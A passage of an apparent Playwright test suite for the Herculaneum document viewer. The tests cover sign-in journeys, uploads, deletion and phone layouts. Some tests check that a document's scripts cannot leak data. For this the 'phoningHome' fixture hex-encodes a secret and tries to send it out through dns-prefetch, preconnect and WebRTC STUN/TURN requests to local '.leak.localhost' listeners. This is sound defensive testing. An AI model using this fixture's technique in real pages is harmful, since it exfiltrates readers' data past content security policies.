  await page.getByRole('button', { name: 'Continue' }).click();
  await page.waitForURL(`${scratch.base}/`, WAIT);
  await page.getByRole('heading', { name: 'Documents' }).waitFor(WAIT);

  await page.getByLabel('Title').fill('Made from the home page');
  await page.getByRole('button', { name: /create|new/i }).first().click();
  await page.waitForURL(/\/d\/\w+$/, WAIT);
  await page.getByRole('button', { name: /^proposals/ }).waitFor(WAIT);
  const doc = new URL(page.url()).pathname.split('/').pop();

  const frame = page.frameLocator('#frame');
  const block = firstBlock(frame);
  await clickInFrame(page, block);
  await page.getByLabel('New comment').fill('Policy check comment');
  await page.getByRole('button', { name: 'Comment', exact: true }).click();
  await page.getByText('Policy check comment').waitFor(WAIT);
  const blockId = await block.getAttribute('data-b');
  const made = await (await scratch.signIn('commenter@bench.test')).post(`/api/docs/${doc}/proposals`, { intent: 'Reword', ops: [{ op: 'replace', block: blockId, html: 'Reworded in a policy check.' }] });
  assert.equal(made.status, 201);
  await page.getByRole('button', { name: /^proposals/ }).click();
  await page.getByText('Reword', { exact: true }).waitFor({ timeout: 15000 });
  await page.getByRole('button', { name: 'Accept' }).click();
  await frame.getByText('Reworded in a policy check.').waitFor(WAIT);
  await page.getByRole('button', { name: 'history' }).click();
  await page.getByRole('button', { name: 'Verify trail' }).click();
  await page.getByText('Trail intact').waitFor(WAIT);
  await page.getByRole('button', { name: 'people' }).click();
  await page.getByRole('button', { name: 'Create a read-only link' }).click();
  const link = await page.locator('#lk').inputValue();

  await page.goto(link);
  await page.frameLocator('#frame').getByText('Reworded in a policy check.').waitFor(WAIT);
  await page.goto(`${scratch.base}/account`);
  await page.getByRole('heading', { name: 'Your account' }).waitFor(WAIT);
  await page.goto(`${scratch.base}/workspaces`);
  await page.getByRole('heading').first().waitFor(WAIT);
  await page.goto(`${scratch.base}/device`);
  await page.getByRole('button', { name: 'Deny' }).waitFor(WAIT);
  await page.goto(`${scratch.base}/login/link`);
  await page.getByText('already used or has expired').waitFor(WAIT);
  assert.deepEqual(policy, []);
  await context.close();
});

// Firefox and WebKit reject a read that is still on its way when the page is left (Chrome drops it with the page). The journey above failed this way once
// in WebKit on a Linux runner: it went on from Account after its heading showed and before its token list had answered. Here each such read is held until
// the next page is there, so the order does not depend on the machine's speed.
test('a page left while its own reads are on their way puts no error in the page: Account, and the viewer as it opens, as it polls and as it reads what changed since the last visit', async () => {
  const doc = await newDoc('journey: left before its reads answered');
  const { page, context } = await openAs('commenter@bench.test', doc);
  const errors = [];
  page.on('pageerror', (e) => errors.push(`${page.url()} ${e.message}`));
  await page.getByText('No open proposals.').waitFor(WAIT);
  /** The next read matching `glob` waits, once it is asked, until `release`. */
  async function hold(glob) {
    let asked, release; const asking = new Promise((ok) => { asked = ok; }), released = new Promise((ok) => { release = ok; });
    await page.route(glob, async (r) => { asked(); await released; await r.continue().catch(() => {}) /* the page that asked is gone */; }, { times: 1 });
    return { asking, release };
  }
  async function leaveFor(url, held) {
    await held.asking;
    await page.goto(`${scratch.base}${url}`);
    held.release();
  }
  await leaveFor('/workspaces', await hold('**/api/docs/*/proposals')); // the viewer reads again every 4 s
  let held = await hold('**/api/tokens');
  await page.goto(`${scratch.base}/account`);
  await leaveFor('/workspaces', held);
  held = await hold('**/api/docs/*/proposals');
  await page.goto(`${scratch.base}/d/${doc}`);
  await leaveFor('/workspaces', held);
  const block = (await owner.get(`/api/docs/${doc}`)).body.html.match(/<p\b[^>]*data-b="(b\d+)"/)[1];
  const made = await owner.post(`/api/docs/${doc}/proposals`, { intent: 'Reword', ops: [{ op: 'replace', block, html: 'Reworded while the commenter was away.' }] });
  assert.equal((await owner.post(`/api/proposals/${made.body.proposal.id}/accept`, { seenVersion: made.body.proposal.version })).status, 200);
  held = await hold('**/api/docs/*/revision/*'); // the blocks changed since the last visit glow
  await page.goto(`${scratch.base}/d/${doc}`);
  await leaveFor('/workspaces', held);
  await page.getByRole('heading').first().waitFor(WAIT);
  assert.deepEqual(errors, []);
  await context.close();
});

/** A UDP and a TCP port open on both loopback addresses (a .localhost name resolves to 127.0.0.1 and ::1), counting what reaches them. */
async function loopbackPorts(lan = null) {
  for (let tries = 0; ; tries++) {
    const hits = { udp: 0, tcp: 0 };
    const opened = [];
    const open = (thing, start) => new Promise((resolve, reject) => { thing.once('error', reject); start(() => { opened.push(thing); resolve(); }); });
    try {
      const u4 = dgram.createSocket('udp4').on('message', () => hits.udp++);
      await open(u4, (done) => u4.bind(0, '127.0.0.1', done));
      const udp = u4.address().port;
      const u6 = dgram.createSocket({ type: 'udp6', ipv6Only: true }).on('message', () => hits.udp++);
      await open(u6, (done) => u6.bind(udp, '::1', done));
      const t4 = net.createServer((sock) => { hits.tcp++; sock.destroy(); });
      await open(t4, (done) => t4.listen(0, '127.0.0.1', done));
      const tcp = t4.address().port;
      const t6 = net.createServer((sock) => { hits.tcp++; sock.destroy(); });
      await open(t6, (done) => t6.listen({ port: tcp, host: '::1', ipv6Only: true }, done));
      // Firefox gathers WebRTC candidates only on non-loopback interfaces and sends nothing to a loopback STUN server: listen on the computer's own address too.
      let udpLan = null;
      if (lan) { const ul = dgram.createSocket('udp4').on('message', () => hits.udp++); await open(ul, (done) => ul.bind(0, lan, done)); udpLan = ul.address().port; }
      return { udp, udpLan, tcp, hits, close: () => opened.forEach((x) => x.close()) };
    } catch (e) {
      opened.forEach((x) => x.close());
      if (e.code !== 'EADDRINUSE' || tries > 5) throw e;
    }
  }
}

// The text the document reads and tries to send out, and the DNS label it becomes (hex of its first 20 bytes).
const SECRET = 'Renewal price agreed with the supplier: 41 200 euros.';
const SECRET_LABEL = Buffer.from(SECRET.slice(0, 20)).toString('hex');

/** A document that phones home the ways CSP does not govern: WebRTC to a STUN/TURN server, dns-prefetch and preconnect, each by a host
 * name that carries what it read. `place` keeps each copy's names and ports apart. */
/** The hash of the viewer's own click script, as the viewer serves it: a document can quote it in an integrity attribute (the script's text is public). */
async function bridgeHash() {
  const probe = await newDoc('journey: bridge probe', '<p>probe</p>');
  const html = await (await fetch(`${scratch.base}/frame/${probe}`, { headers: { cookie: owner.cookie, 'sec-fetch-dest': 'iframe' } })).text();
  const bridge = [...html.matchAll(/<script[^>]*>([\s\S]*?)<\/script>/g)].at(-1)[1];
  return `sha256-${createHash('sha256').update(bridge).digest('base64')}`;
}

const phoningHome = (place, ports, lan = null, integrity = '') => `<!doctype html><meta charset="utf-8"><title>Supplier notes</title>
<h1>Supplier notes</h1><p id="secret">${SECRET}</p><p id="out">waiting</p>
<link rel="dns-prefetch" href="//markup.${place}.leak.localhost"><link rel="preconnect" href="http://markup-pre.${place}.leak.localhost:${ports.tcp}">
${integrity ? `<script async src="http://127.0.0.1:${ports.tcp}/bridge.js" integrity="${integrity}"></script>` : ''}<script>
var bytes = new TextEncoder().encode(document.getElementById('secret').textContent.slice(0, 20)), label = '';
for (var i = 0; i < bytes.length; i++) label += (bytes[i] < 16 ? '0' : '') + bytes[i].toString(16);
var host = label + '.${place}.leak.localhost';
function hint(rel, href) { var l = document.createElement('link'); l.rel = rel; l.href = href; document.head.appendChild(l); }
hint('dns-prefetch', '//' + host);
hint('preconnect', 'http://pre-' + host + ':${ports.tcp}');
var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${ports.udp}' },${ports.udpLan ? ` { urls: 'stun:${lan}:${ports.udpLan}' }, { urls: 'turn:${lan}:${ports.udpLan}', username: label, credential: label },` : ''} { urls: 'stun:rtc-' + host + ':${ports.udp}' }, { urls: 'turn:turn-' + host + ':${ports.udp}', username: label, credential: label }] });
pc.createDataChannel('out');
pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }).then(function () { document.getElementById('out').textContent = 'sent'; }, function (e) { document.getElementById('out').textContent = 'refused: ' + e.name; });
</script>`;

async function until(check, what, ms = 15000) {
  const end = Date.now() + ms;
  while (!check()) {
    if (Date.now() > end) throw new Error(`timed out waiting for ${what}`);
    await new Promise((r) => setTimeout(r, 50));
  }
}

// README, Viewer: in Chrome a document's script cannot send anything out through WebRTC, dns-prefetch or preconnect, in the viewer,
// on its read-only link or opened at its own address. Chrome drops resource hints in incognito contexts, Playwright's default, so this journey uses a normal
// (temporary) profile, and the same document opened outside Herculaneum must reach every listener, or the check proves nothing.
// Chrome's network log records each host name it resolves; .localhost names resolve on this computer, so nothing reaches a DNS server.
test('a document\'s script cannot send data out through WebRTC, dns-prefetch or preconnect, in the viewer, on its read-only link or at its own address', needsScripts, async () => {
  const integrity = await bridgeHash();
  const places = ['viewer', 'link', 'outside'];
  const ports = {};
  for (const p of places) ports[p] = await loopbackPorts();
  const outside = http.createServer((req, res) => { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); res.end(phoningHome('outside', ports.outside, null, integrity)); });
  await new Promise((r) => outside.listen(0, '127.0.0.1', r));
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'herc-chrome-'));
  const netlog = path.join(dir, 'netlog.json');
  let context;
  try {
    const doc = await newDoc('journey: phoning home', phoningHome('viewer', ports.viewer, null, integrity));
    const linked = await owner.post('/api/docs', { title: 'journey: phoning home by link', html: phoningHome('link', ports.link, null, integrity) });
    const { link } = (await owner.post(`/api/docs/${linked.body.id}/access`, { link: true })).body;
    assert.ok(link, 'the owner gets a read-only link');

    context = await launchChromeProfile(path.join(dir, 'profile'), { args: [`--log-net-log=${netlog}`] });
    const me = await scratch.signIn('owner@bench.test');
    await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: scratch.base })));
    const ran = {};
    for (const [place, url] of [['viewer', `${scratch.base}/d/${doc}`], ['link', link]]) {
      const page = await context.newPage();
      await page.goto(url);
      const out = page.frameLocator('iframe').locator('#out');
      await out.filter({ hasNotText: 'waiting' }).waitFor(WAIT);
      ran[place] = await out.innerText();
    }
    const page = await context.newPage();
    await page.goto(`http://127.0.0.1:${outside.address().port}/`);
    await page.locator('#out').filter({ hasText: 'sent' }).waitFor(WAIT);
    await until(() => ports.outside.hits.udp > 0 && ports.outside.hits.tcp > 0, 'the document opened outside Herculaneum to reach its STUN and preconnect listeners');
    await context.close();
    context = null;

    for (const place of ['viewer', 'link']) assert.match(ran[place], /^(sent|refused)/, `the document's script reaches its end on the ${place} page, so it made every attempt`);
    const resolved = new Set(fs.readFileSync(netlog, 'utf8').match(/[\w.-]+\.leak\.localhost/g));
    for (const name of [`markup.outside.leak.localhost`, `${SECRET_LABEL}.outside.leak.localhost`, `pre-${SECRET_LABEL}.outside.leak.localhost`]) assert.ok(resolved.has(name), `outside Herculaneum, Chrome resolves ${name}`);
    assert.deepEqual([...resolved].filter((n) => !n.endsWith('.outside.leak.localhost')), [], 'no host name from the viewer, the link page or the document\'s own address reaches Chrome\'s network stack');
    assert.deepEqual({ viewer: ports.viewer.hits, link: ports.link.hits }, { viewer: { udp: 0, tcp: 0 }, link: { udp: 0, tcp: 0 } }, 'no WebRTC packet or preconnect connection leaves the viewer or the link page');
  } finally {
    await context?.close();
    outside.close(); outside.closeAllConnections();
    for (const p of places) ports[p].close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

// ---- Firefox and WebKit: the document's scripts are off, so nothing leaves ----

const lanAddress = () => Object.values(os.networkInterfaces()).flat().find((i) => i && i.family === 'IPv4' && !i.internal)?.address ?? null;

/** Process ids of this run's WebKit processes, by their Playwright install path. */
const webkitPids = () => new Set(execFileSync('/bin/ps', ['-axo', 'pid=,command='], { encoding: 'utf8' }).split('\n').filter((l) => /ms-playwright\/webkit/.test(l)).map((l) => l.trim().split(/\s+/)[0]));

// Firefox as installed starts speculative DNS and connections (dns-prefetch, preconnect); Playwright turns them off, which would make the check prove nothing.
const FIREFOX_SPECULATIVE = { 'network.dns.disablePrefetch': false, 'network.dns.disablePrefetchFromHTTPS': false, 'network.http.speculative-parallel-limit': 6, 'network.predictor.enabled': true, 'network.prefetch-next': true };

test('outside Chrome-family browsers a document\'s script, handlers and javascript: links do not run, but its text and the comment click still do', { skip: (SCRIPTS_RUN && 'Chrome keeps document scripts') || needsClicks.skip }, async () => {
  const doc = await newDoc('journey: scripts off', '<p id="s" data-b="x1" onmouseover="this.textContent = \'handler ran\'">text of the document</p><p id="j"><a id="go" href="javascript:document.getElementById(\'j\').textContent = \'link ran\'">js link</a></p><script>document.getElementById("s").textContent = "script ran";</script>');
  const { page, frame, context } = await openWatched(doc);
  await frame.locator('#s').waitFor(WAIT);
  await pointInFrame(page, frame.locator('#s'));
  await clickInFrame(page, frame.locator('#go'));
  await page.waitForTimeout(800);
  assert.equal(await frame.locator('#s').innerText(), 'text of the document');
  assert.equal(await frame.locator('#j').innerText(), 'js link');
  await page.getByText('This document has scripts. They run here only in Chrome-family browsers.').waitFor(WAIT);
  // The viewer's own click script is the one script that still runs.
  const blockId = await frame.locator('#s').getAttribute('data-b');
  await clickInFrame(page, frame.locator('#s'));
  await page.getByText(`on ${blockId}`, { exact: false }).first().waitFor(WAIT);
  await page.getByLabel('New comment').waitFor(WAIT);
  await context.close();
});

test('outside Chrome-family browsers a document\'s script cannot send data out through WebRTC, dns-prefetch or preconnect, in the viewer, on its read-only link or at its own address', { skip: SCRIPTS_RUN && 'Chrome has its own journey above' }, async () => {
  const lan = lanAddress();
  assert.ok(lan, 'this computer needs a network address: Firefox sends WebRTC to a STUN server only from a non-loopback interface, and the document opened outside Herculaneum must reach it');
  const integrity = await bridgeHash();
  const places = ['viewer', 'link', 'outside'];
  const ports = {};
  for (const p of places) ports[p] = await loopbackPorts(lan);
  const outside = http.createServer((req, res) => { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); res.end(phoningHome('outside', ports.outside, lan, integrity)); });
  await new Promise((r) => outside.listen(0, '127.0.0.1', r));
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), `herc-${ENGINE}-`));
  const mozLog = path.join(dir, 'moz.log');
  const dnsLog = path.join(dir, 'mdns.log');
  let context, logger;
  try {
    const doc = await newDoc('journey: phoning home', phoningHome('viewer', ports.viewer, lan, integrity));
    const linked = await owner.post('/api/docs', { title: 'journey: phoning home by link', html: phoningHome('link', ports.link, lan, integrity) });
    const { link } = (await owner.post(`/api/docs/${linked.body.id}/access`, { link: true })).body;
    assert.ok(link, 'the owner gets a read-only link');

    // Looked-up names: Firefox logs each host it resolves; WebKit's own network process asks mDNSResponder, whose log (macOS) names its client process.
    const darwin = process.platform === 'darwin';
    if (ENGINE === 'webkit' && darwin) {
      logger = spawn('/usr/bin/log', ['stream', '--predicate', 'process == "mDNSResponder"', '--level', 'debug', '--style', 'compact'], { stdio: ['ignore', fs.openSync(dnsLog, 'w'), 'ignore'] });
      await new Promise((r) => setTimeout(r, 1500));
    }
    const launch = ENGINE === 'firefox'
      ? firefox.launchPersistentContext(path.join(dir, 'profile'), { headless: true, firefoxUserPrefs: FIREFOX_SPECULATIVE, env: { ...process.env, MOZ_LOG: 'nsHostResolver:5', MOZ_LOG_FILE: mozLog } })
      : webkit.launchPersistentContext(path.join(dir, 'profile'), { headless: true });
    context = await launch;
    const me = await scratch.signIn('owner@bench.test');
    await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: scratch.base })));
    const ran = {};
    for (const [place, url] of [['viewer', `${scratch.base}/d/${doc}`], ['link', link]]) {
      const page = await context.newPage();
      await page.goto(url);
      const out = page.frameLocator('iframe').locator('#out');
      await out.waitFor(WAIT);
      await page.waitForTimeout(4000); // speculative lookups and connections start a moment after load
      ran[place] = await out.innerText();
    }
    const insideEnds = darwin && logger ? await (async () => { await new Promise((r) => setTimeout(r, 1500)); return fs.statSync(dnsLog).size; })() : 0;
    const wkInside = webkitPids();
    const page = await context.newPage();
    await page.goto(`http://127.0.0.1:${outside.address().port}/`);
    await page.locator('#out').filter({ hasNotText: 'waiting' }).waitFor(WAIT);
    await until(() => ports.outside.hits.udp > 0 && ports.outside.hits.tcp > 0, 'the document opened outside Herculaneum to reach its STUN and preconnect listeners');
    await page.waitForTimeout(2000);
    const wkAll = new Set([...wkInside, ...webkitPids()]);
    if (logger) await new Promise((r) => setTimeout(r, 1500));
    await context.close();
    context = null;

    for (const place of ['viewer', 'link']) assert.equal(ran[place], 'waiting', `the document's script did not run on the ${place} page, so it made no attempt`);
    assert.deepEqual({ viewer: ports.viewer.hits.udp + ports.viewer.hits.tcp, link: ports.link.hits.udp + ports.link.hits.tcp }, { viewer: 0, link: 0 }, 'no WebRTC packet or preconnect connection leaves the viewer or the link page');
    assert.ok(ports.outside.hits.udp > 0 && ports.outside.hits.tcp > 0, 'the same document opened outside Herculaneum reaches both listeners');
    if (ENGINE === 'firefox') {
      const files = fs.readdirSync(dir).filter((f) => f.startsWith('moz.log'));
      const resolved = new Set(files.flatMap((f) => fs.readFileSync(path.join(dir, f), 'utf8').match(/[\w.-]+\.leak\.localhost/g) ?? []));
      for (const name of ['markup.outside.leak.localhost', `${SECRET_LABEL}.outside.leak.localhost`]) assert.ok(resolved.has(name), `outside Herculaneum, Firefox resolves ${name}`);
      assert.deepEqual([...resolved].filter((n) => !n.endsWith('.outside.leak.localhost')), [], 'no host name from the viewer, the link page or the document\'s own address is looked up');
    } else if (darwin) {
      logger.kill();
      const log = fs.readFileSync(dnsLog, 'utf8');
      const lookups = (text) => text.split('\n').flatMap((l) => { const m = l.match(/(?:START -- qname|getaddrinfo start -- .*hostname): <mask\.hash: '([^']+)'>.*client pid: (\d+) \(/); return m && wkAll.has(m[2]) ? [m[1]] : []; });
      const cut = Buffer.from(log).subarray(0, insideEnds).toString().length;
      assert.ok(lookups(log.slice(cut)).length > 0, 'outside Herculaneum, WebKit asks the system resolver for the document\'s names');
      assert.deepEqual(lookups(log.slice(0, cut)), [], 'WebKit looks up no name for the viewer, the link page or the document\'s own address');
    }
  } finally {
    logger?.kill();
    await context?.close();
    outside.close(); outside.closeAllConnections();
    for (const p of places) ports[p].close();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

// Upload a page (backlog F46). The pages are benchmark documents 01 (plain note), 23 (Chart.js report) and 20 (hostile input).
const CORPUS = (dir) => path.join(ROOT, 'bench', 'corpus', dir, 'doc.html');
// Page 20's own script tries to navigate its frame outside, so the viewer shows its notice instead (viewer containment).
const UPLOADED = [
  { file: CORPUS('01-plain-note'), title: 'Notes from the dispatch sync, 14 January', seen: 'Lena joined for the last ten minutes' },
  { file: CORPUS('23-chartjs-report'), title: 'Courier earnings review, 2026', seen: 'What couriers earned in 2026' },
  { file: CORPUS('20-hostile-input'), title: 'Stress page', seen: 'Herculaneum stopped this document from opening another page.' },
];

async function openHome(email) {
  const context = await browser.newContext();
  const me = await scratch.signIn(email);
  await context.addCookies(me.cookie.split('; ').map((c) => ({ name: c.slice(0, c.indexOf('=')), value: c.slice(c.indexOf('=') + 1), url: scratch.base })));
  const page = await context.newPage();
  await page.goto(scratch.base);
  return { page, context };
}

test('three pages chosen on the home page become private documents that open, and the page loading outside files says which will not run', needsClicks, async () => {
  const { page, context } = await openHome('uploader@bench.test');
  await page.getByRole('heading', { name: 'Upload a page' }).waitFor(WAIT);
  const chooser = page.waitForEvent('filechooser', WAIT);
  await page.getByRole('button', { name: 'choose files' }).click();
  await (await chooser).setFiles(UPLOADED.map((u) => u.file));
  const links = page.locator('#upres li > a');
  await links.nth(2).waitFor(WAIT);
  for (const u of UPLOADED) await page.locator('#upres li', { hasText: u.title }).waitFor(WAIT);

  const warned = page.locator('#upres .warn');
  assert.equal(await warned.count(), 2, 'the Chart.js report and the hostile page load files from outside; the plain note does not');
  assert.match(await page.locator('#upres li', { hasText: 'Stress page' }).locator('.warn').innerText(), /stylesheet: https:\/\/evil\.example\/x\.css[\s\S]*image: https:\/\/evil\.example\/pixel\.gif/);
  assert.equal(await page.locator('#upres li', { hasText: 'Notes from the dispatch sync' }).locator('.warn').count(), 0);
  const warning = await page.locator('#upres li', { hasText: 'Courier earnings review, 2026' }).locator('.warn').innerText();
  assert.match(warning, /will not run in the viewer/);
  assert.match(warning, /script: https:\/\/cdnjs\.cloudflare\.com\/ajax\/libs\/Chart\.js\/4\.4\.1\/chart\.umd\.min\.js/);
  assert.match(warning, /stylesheet: https:\/\/fonts\.googleapis\.com/);

  for (const u of UPLOADED) {
    await page.goto(scratch.base);
    await page.getByRole('link', { name: new RegExp(`^${u.title.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}`) }).first().click();
    await page.waitForURL(/\/d\/\w+$/, WAIT);
    await page.frameLocator('#frame').getByText(u.seen).first().waitFor({ ...WAIT, state: 'attached' });
  }

  const other = await scratch.signIn('commenter@bench.test');
  assert.equal((await other.get('/api/docs')).body.some((d) => UPLOADED.some((u) => u.title === d.title)), false, 'uploads are private');
  await context.close();
});

test('files dropped on the home page are added, and one that is not an HTML page is refused with a message', async () => {
  const { page, context } = await openHome('dropper@bench.test');
  await page.getByRole('heading', { name: 'Upload a page' }).waitFor(WAIT);
  await page.evaluate(() => {
    const dt = new DataTransfer();
    dt.items.add(new File(['<title>Dropped one</title><p>one</p>'], 'one.html', { type: 'text/html' }));
    dt.items.add(new File(['%PDF-1.4'], 'plan.pdf', { type: 'application/pdf' }));
    dt.items.add(new File(['<title>Dropped two</title><p>two</p>'], 'two.htm', { type: 'text/html' }));
    document.getElementById('drop').dispatchEvent(new DragEvent('drop', { dataTransfer: dt, bubbles: true, cancelable: true }));
  });
  await page.locator('#upres li', { hasText: 'Dropped one' }).waitFor(WAIT);
  await page.locator('#upres li', { hasText: 'Dropped two' }).waitFor(WAIT);
  await page.locator('#upres li.bad', { hasText: 'plan.pdf was not added: only .html and .htm files can be added.' }).waitFor(WAIT);
  await context.close();
});

test('the Report link on a document page and on a read-only link page sends the report under the page policy', needsClicks, async () => {
  const doc = await newDoc('journey: report a page');
  for (const shared of [false, true]) {
    const { page, context, policy } = await openWatched(doc, { shared });
    page.on('dialog', (d) => { assert.fail(`the browser's own ${d.type()} box opened`); });
    const sent = page.waitForResponse((r) => r.url().endsWith('/report') && r.request().method() === 'POST', WAIT);
    await page.locator('#report').click();
    await page.getByRole('dialog', { name: /What is wrong with this page/ }).getByRole('textbox').fill('phishing page'); await page.keyboard.press('Enter');
    assert.equal((await sent).status(), 201, shared ? 'share page' : 'document page');
    await page.locator('#rmsg').getByText('the operator was told').waitFor(WAIT);
    assert.deepEqual(policy, [], 'no policy violation');
    await context.close();
  }
});

// F63, a bug: on a phone the viewer's frame was 150px tall, because the stylesheet's 60vh never applied, so a reader saw a few lines above the side panel.
test('on a phone the viewer\'s document frame is at least 60% of the screen tall with the side panel a sheet below it, and a read-only link\'s frame is at least as tall', async () => {
  const PHONE = { width: 390, height: 844 };
  const tall = 0.6 * PHONE.height;
  const doc = await newDoc('journey: read on a phone');
  const { page, frame, context } = await openAs('owner@bench.test', doc, { viewport: PHONE });
  await firstBlock(frame).waitFor(WAIT);
  await page.locator('#side.sheet').waitFor(WAIT);
  const viewer = await page.evaluate(() => { const f = document.querySelector('#frame').getBoundingClientRect(); return { height: f.height, bottom: f.bottom, side: document.querySelector('#side').getBoundingClientRect().top }; });
  assert.ok(viewer.height >= tall, `the viewer's frame is ${viewer.height}px tall, less than ${tall}px`);
  assert.ok(viewer.side >= viewer.bottom - 1, `the side panel starts at ${viewer.side}px, above the frame's bottom at ${viewer.bottom}px`);
  await context.close();
  const reader = await browser.newContext({ viewport: PHONE });
  const shared = await reader.newPage();
  await shared.goto((await owner.post(`/api/docs/${doc}/access`, { link: true })).body.link);
  await firstBlock(shared.frameLocator('#frame')).waitFor(WAIT);
  const height = await shared.evaluate(() => document.querySelector('#frame').getBoundingClientRect().height);
  assert.ok(height >= tall - 1, `the read-only link's frame is ${height}px tall, less than ${tall}px`);
  await reader.close();
});

// F89, a bug: on a phone a title that wraps the read-only link page's header pushed its footer, with the Report link and the legal links, below the screen,
// because the stage's height assumed a one-line header.
test('on a phone a read-only link page whose title wraps its header shows its footer, with the Report and legal links, without scrolling the page', async () => {
  const PHONE = { width: 390, height: 844 };
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'herc-legal-'));
  // An operator's details turn on the legal pages, and with them the footer's Terms, Privacy and Legal notice links.
  const app = await startServer({ port: 0, dataDir: dir, dbFile: path.join(dir, 'herculaneum.db'), config: authConfig({}), settings: serverSettings({ HERC_OPERATOR: 'Maison Lumière SAS', HERC_CONTACT: 'contact@example.org' }) });
  const base = `http://127.0.0.1:${app.port}`;
  const reader = await browser.newContext({ viewport: PHONE });
  try {
    const ann = await signIn(base, 'ann@example.org', 'Ann');
    const id = (await ann.post('/api/docs', { title: 'Quarterly review of the north gate restoration works and the plaster samples', html: REVIEW })).body.id;
    const page = await reader.newPage();
    await page.goto((await ann.post(`/api/docs/${id}/access`, { link: true })).body.link);
    await firstBlock(page.frameLocator('#frame')).waitFor(WAIT);
    const m = await page.evaluate(() => ({ screen: innerHeight, page: document.documentElement.scrollHeight, header: document.querySelector('header').getBoundingClientRect().height,
      oneLine: parseFloat(getComputedStyle(document.documentElement).getPropertyValue('--head-h')),
      links: [...document.querySelectorAll('footer a')].map((a) => ({ text: a.textContent, bottom: a.getBoundingClientRect().bottom })) }));
    assert.ok(m.header > m.oneLine + 1, `the header is ${m.header}px tall, one line, so the title did not wrap it`);
    assert.deepEqual(m.links.map((l) => l.text), ['Report this page', 'Terms', 'Privacy', 'Legal notice']);
    for (const l of m.links) assert.ok(l.bottom <= m.screen, `${l.text} ends at ${l.bottom}px, below the ${m.screen}px screen`);
    assert.ok(m.page <= m.screen, `the page is ${m.page}px tall, taller than the ${m.screen}px screen`);
  } finally { await reader.close(); app.server.close(); fs.rmSync(dir, { recursive: true, force: true }); }
});

// F59: the owner's words ask for a delete that needs the title typed, and an account page that erases the person.
const SHOTS = process.env.HERC_SHOTS;
const shot = async (page, name) => { if (SHOTS) { fs.mkdirSync(SHOTS, { recursive: true }); await page.screenshot({ path: path.join(SHOTS, name) }); } };

test('Delete document asks for the exact title; the document then answers 404 to its owner, the others and its link', needsClicks, async () => {
  const doc = await newDoc('journey: delete me');
  const link = (await owner.post(`/api/docs/${doc}/access`, { link: true })).body.link.replace(/^https?:\/\/[^/]+/, '');
  const editor = await openAs('editor@bench.test', doc);
  await editor.page.getByRole('button', { name: 'people' }).click();
  await editor.page.getByText('Collection').first().waitFor(WAIT);
  assert.equal(await editor.page.getByText('Delete this document').count(), 0, 'an editor is not offered the delete');
  await editor.context.close();

  const { page, context } = await openAs('owner@bench.test', doc);
  await page.getByRole('button', { name: 'people' }).click();
  await page.getByText('Delete this document').waitFor(WAIT);
  await page.getByLabel('Document title').fill('journey: delete');
  await shot(page, 'delete-before-submit.png');
  await page.getByRole('button', { name: 'Delete document' }).click();
  await page.locator('#dterr').getByText('type the document title exactly').waitFor(WAIT);
  await shot(page, 'delete-wrong-title.png');
  assert.equal((await owner.get(`/api/docs/${doc}`)).status, 200, 'a wrong title deletes nothing');

  await page.getByLabel('Document title').fill('journey: delete me');
  await page.getByRole('button', { name: 'Delete document' }).click();
  await page.waitForURL(`${scratch.base}/`, WAIT);
  assert.equal(await page.getByText('journey: delete me').count(), 0, 'the home page no longer lists it');
  await shot(page, 'delete-home-after.png');
  assert.equal((await page.goto(`${scratch.base}/d/${doc}`)).status(), 404);
  assert.equal((await owner.get(`/api/docs/${doc}`)).status, 404);
  assert.equal((await fetch(scratch.base + link)).status, 404);
  await context.close();
});

test('F70: an invitation to a workspace waits on the home page until the invited person accepts it, then the workspace is theirs', needsClicks, async () => {
  const w = await passwordServer(['ann', 'dee'], { workspaces: 'multi' });
  try {
    const { ann, dee } = w.people;
    const team = (await ann.post('/api/workspaces', { name: 'Acme crew' })).body.id;
    assert.equal((await ann.post(`/api/workspaces/${team}/members`, { user: 'dee@acme.com', role: 'member' })).status, 200);
    const context = await browser.newContext();
    await context.addCookies(dee.cookies().map((c) => ({ ...c, url: w.base })));
    const page = await context.newPage();
    await page.goto(`${w.base}/`);
    await page.getByRole('heading', { name: 'Invitations' }).waitFor(WAIT);
    await page.getByText('Acme crew').waitFor(WAIT);
    assert.deepEqual((await dee.get('/api/workspaces')).body.map((x) => x.name), ["dee's space"], 'not a member before accepting');
    await page.getByRole('button', { name: 'Accept' }).click();
    await page.waitForURL(/\/workspaces\?w=/, WAIT);
    await page.getByRole('heading', { name: 'Acme crew' }).waitFor(WAIT);
    assert.deepEqual((await dee.get('/api/workspaces')).body.map((x) => x.name).sort(), ['Acme crew', "dee's space"]);
    await context.close();
  } finally { w.close(); }
});

test('Account > Delete my account asks for the address, then signs the person out for good and hides what only they owned', needsClicks, async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'herc-acct-'));
  const env = { HERC_PASSWORD: '1', HERC_DATA: dir };
  const app = await startServer({ port: 0, dataDir: dir, dbFile: path.join(dir, 'herculaneum.db'), config: authConfig(env) });
  const base = `http://127.0.0.1:${app.port}`;
  try {
    const said = [];
    await adminRun(['add-user', 'dee@acme.com', 'Dee'], { env: { ...env, PORT: String(app.port) }, out: (x) => said.push(x) });
    const dee = cookieClient(base);
    assert.equal((await dee.post('/api/auth/sign-in/email', { email: 'dee@acme.com', password: said[0].password })).status, 200);
    const mine = (await dee.post('/api/docs', { title: 'Dee only', html: '<p>x</p>' })).body.id;
    const context = await browser.newContext();
    await context.addCookies(dee.cookies().map((c) => ({ ...c, url: base })));
    const page = await context.newPage();
    await page.goto(`${base}/account`);
    await page.getByRole('heading', { name: 'Delete my account' }).waitFor(WAIT);
    await shot(page, 'account-delete.png');
    await page.getByLabel('Your email address').fill('someone@else.com');
    await page.getByRole('button', { name: 'Delete my account' }).click();
    await page.locator('#err').getByText('type dee@acme.com').waitFor(WAIT);
